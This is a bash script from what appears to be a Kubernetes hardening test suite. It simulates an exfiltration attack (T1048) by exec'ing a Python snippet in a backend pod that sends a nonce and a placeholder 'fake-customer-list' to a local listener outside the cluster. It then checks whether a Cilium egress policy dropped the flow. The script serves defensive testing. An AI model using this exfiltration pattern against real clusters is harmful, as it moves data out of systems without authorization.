#!/usr/bin/env bash
# Attack 05: exfiltration. The backend pod sends data to a server outside the cluster (T1048).
# The target is the listener container on the kind Docker network (scripts/listener.sh), so the result
# does not depend on internet access. The exec stands in for the attacker's foothold in the backend.
# Baseline: nothing restricts egress, so the data arrives.
# Hardened: default-deny egress in shop; the backend may only reach the database, DNS and the API server.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
attack_init 05 egress-exfiltration
require_tools docker

EVIDENCE_DIR="${RESULTS_DIR}/evidence"

# Setup, as admin. If this fails the script stops and the result is ERROR, not BLOCKED.
LISTENER_IP="$(bash "${REPO_ROOT}/scripts/listener.sh" up)"
[[ -n "${LISTENER_IP}" ]]
POD="$(live_pod "${NAMESPACE}" app=backend)"
[[ -n "${POD}" ]]
# A fresh random value per run: finding it in the listener's log proves THIS run's data arrived.
NONCE="$(python3 -I -c 'import secrets; print(secrets.token_hex(8))')"
URL="http://${LISTENER_IP}:${LISTENER_PORT}/exfil?nonce=${NONCE}&data=fake-customer-list"

# The snippet runs in the backend with the python already in the image. It prints one marker line:
#   SENT ...   the listener answered                      (the receiver's log is checked below)
#   ERR ...    timeout, refused, anything else            (judged below, never a block by itself)
SINCE="$(now_utc)"
rc=0
out="$(kubectl -n "${NAMESPACE}" exec -i "${POD}" -- python - "${URL}" 2>&1 <<'PY'
import sys, urllib.request
try:
    with urllib.request.urlopen(sys.argv[1], timeout=5) as r:
        print("SENT http_%d %s" % (r.status, r.read().decode().strip()))
except Exception as e:
    print("ERR %s: %s" % (type(e).__name__, e))
    sys.exit(4)
PY
)" || rc=$?

if [[ "${rc}" -eq 0 ]]; then
  # The goal is judged on the RECEIVING side: the listener must have logged this run's nonce.
  got="$(docker logs "${LISTENER_NAME}" 2>&1 | grep -m1 -F "nonce=${NONCE}" || true)"
  if [[ -n "${got}" ]]; then
    out="${out}"$'\n'"KUBESHIELD_EXFIL_RECEIVED ${got}"
  fi
else
  # A failed connection is only a block if Cilium recorded dropping this exact flow because of a policy.
  drop="$(policy_drop "${NAMESPACE}" "${POD}" "${SINCE}" --to-ip "${LISTENER_IP}" --to-port "${LISTENER_PORT}")"
  if [[ -n "${drop}" ]]; then
    out="DENIED POLICY_DROP ${drop}"
  fi
fi

classify "${rc}" "${out}" 'KUBESHIELD_EXFIL_RECEIVED KUBESHIELD_LISTENER_GOT [0-9.]+ /exfil\?nonce=[0-9a-f]+' \
  '^DENIED POLICY_DROP '

mkdir -p "${EVIDENCE_DIR}"
{
  echo "# Attack 05 evidence, state=${ATTACK_STATE}, from pod ${NAMESPACE}/${POD} to ${LISTENER_IP}:${LISTENER_PORT} (outside the cluster), since ${SINCE}"
  echo "${out}"
} >"${EVIDENCE_DIR}/05-egress-exfiltration-${ATTACK_STATE}.txt"
finish
